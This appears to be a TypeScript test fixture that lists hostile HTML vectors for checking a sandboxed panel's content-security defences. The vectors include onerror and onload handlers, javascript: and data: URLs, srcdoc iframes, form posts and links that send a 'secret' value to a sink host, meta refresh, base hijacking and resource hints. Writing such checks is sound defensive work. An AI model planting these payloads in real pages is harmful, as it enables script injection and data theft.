// Hostile markup for the panel checks: every way that markup alone could run script, load something, send something or
// leave the document. Each vector points at its own path on the sink (`/t/<name>`), so the sink's log says which one got
// through, and each one that can run script reports `PWNED-<name>` to the window that embeds the panel.

export interface Vector {
  name: string;
  html: string;
  /** Elements the test clicks (selectors), for the vectors that need a user gesture. */
  click?: string[];
  /** A resource hint: Chromium does not apply CSP to `preconnect` and `dns-prefetch`, so these are tested apart. */
  hint?: boolean;
}

const pwn = (name: string) => `parent.postMessage('PWNED-${name}','*')`;

export function vectors(sink: string): Vector[] {
  const t = (name: string) => `${sink}/t/${name}`;
  return [
    // Images and media (every one is `img-src`, `media-src` or `default-src`).
    { name: "img", html: `<img src="${t("img")}" alt="x">` },
    { name: "img-onerror", html: `<img src="${t("img-onerror")}" onerror="${pwn("img-onerror")}">` },
    { name: "picture-srcset", html: `<picture><source srcset="${t("picture")}"><img srcset="${t("srcset")} 1x"></picture>` },
    { name: "video-audio-track", html: `<video src="${t("video")}" poster="${t("poster")}"><track src="${t("track")}"></video><audio src="${t("audio")}"></audio>` },
    { name: "svg", html: `<svg width="10" height="10" onload="${pwn("svg")}"><image href="${t("svg-image")}"/><use href="${t("svg-use")}#x"/></svg>` },
    { name: "input-image", html: `<input type="image" src="${t("input-image")}">` },
    { name: "css-background", html: `<div style="background:url('${t("css-inline")}');list-style:url('${t("css-list")}');cursor:url('${t("css-cursor")}'),auto">css</div>` },
    { name: "css-style-element", html: `<style>@import url("${t("css-import")}");body{background:url("${t("css-body")}")}@font-face{font-family:x;src:url("${t("font")}")}p::before{content:url("${t("css-content")}")}</style><p style="font-family:x">p</p>` },
    // Script.
    { name: "script-inline", html: `<script>${pwn("script-inline")}</script>` },
    { name: "script-src", html: `<script src="${t("script.js")}"></script><script type="module">import("${t("module.js")}")</script>` },
    { name: "handlers", html: `<input autofocus onfocus="${pwn("autofocus")}"><details open ontoggle="${pwn("toggle")}"><summary>s</summary></details><svg><animate onbegin="${pwn("animate")}" attributeName="x" dur="1s"/></svg><marquee onstart="${pwn("marquee")}">m</marquee><div id="click" onclick="${pwn("click")}" style="width:100px;height:40px">click</div>`, click: ["#click"] },
    { name: "javascript-url", html: `<a id="js" href="javascript:${pwn("javascript-url")}">js</a>`, click: ["#js"] },
    { name: "data-url-script", html: `<script src="data:text/javascript,${pwn("data-script")}"></script><object data="data:text/html,<script>${pwn("data-object")}</script>"></object>` },
    // Frames and embeds: a frame, once there, has a fresh realm with WebRTC in it (NN-02).
    { name: "iframe-src", html: `<iframe src="${t("iframe")}"></iframe>` },
    { name: "iframe-srcdoc", html: `<iframe srcdoc="<script>${pwn("srcdoc")};top.postMessage('PWNED-srcdoc-top','*')</script><img src='${t("srcdoc-img")}'>"></iframe>` },
    { name: "iframe-about-blank", html: `<iframe></iframe><iframe src="about:blank"></iframe>` },
    { name: "iframe-javascript", html: `<iframe src="javascript:${pwn("iframe-javascript")}"></iframe>` },
    { name: "iframe-data", html: `<iframe src="data:text/html,<script>${pwn("iframe-data")}</script>"></iframe>` },
    { name: "object-embed", html: `<object data="${t("object")}" type="text/html"></object><embed src="${t("embed")}"><applet code="x" codebase="${t("applet")}"></applet>` },
    // Forms, navigation, new windows, downloads.
    { name: "form", html: `<form id="f" action="${t("form")}" method="post"><input name="d" value="secret"><button id="submit" type="submit">go</button></form><form action="${t("form2")}"><input id="field" name="q" value="x"></form><button form="f" formaction="${t("formaction")}" id="formaction">fa</button>`, click: ["#submit", "#formaction"] },
    { name: "link-navigation", html: `<a id="nav" href="${t("nav")}?d=secret">nav</a><a id="blank" href="${t("blank")}" target="_blank">blank</a><a id="top" href="${t("top")}" target="_top">top</a><a id="dl" href="${t("download")}" download="x.txt">dl</a><a id="ping" href="#x" ping="${t("ping")}">ping</a>`, click: ["#nav", "#blank", "#top", "#dl", "#ping"] },
    { name: "meta-refresh", html: `<meta http-equiv="refresh" content="0;url=${t("refresh")}">` },
    { name: "base", html: `<base href="${sink}/t/base/"><img src="relative.png"><a id="rel" href="rel">r</a>`, click: ["#rel"] },
    // Resource hints and link elements.
    { name: "link-stylesheet-preload", html: `<link rel="stylesheet" href="${t("link-css")}"><link rel="preload" as="fetch" href="${t("preload")}" crossorigin><link rel="prefetch" href="${t("prefetch")}"><link rel="modulepreload" href="${t("modulepreload")}"><link rel="prerender" href="${t("prerender")}"><link rel="icon" href="${t("icon")}"><link rel="manifest" href="${t("manifest")}">` },
    { name: "preconnect", hint: true, html: `<link rel="preconnect" href="${sink}">` },
    { name: "dns-prefetch", hint: true, html: `<link rel="dns-prefetch" href="${sink}"><meta http-equiv="x-dns-prefetch-control" content="on">` },
    { name: "speculation-rules", hint: true, html: `<script type="speculationrules">{"prefetch":[{"source":"list","urls":["${t("speculation")}"]}]}</script>` },
  ];
}
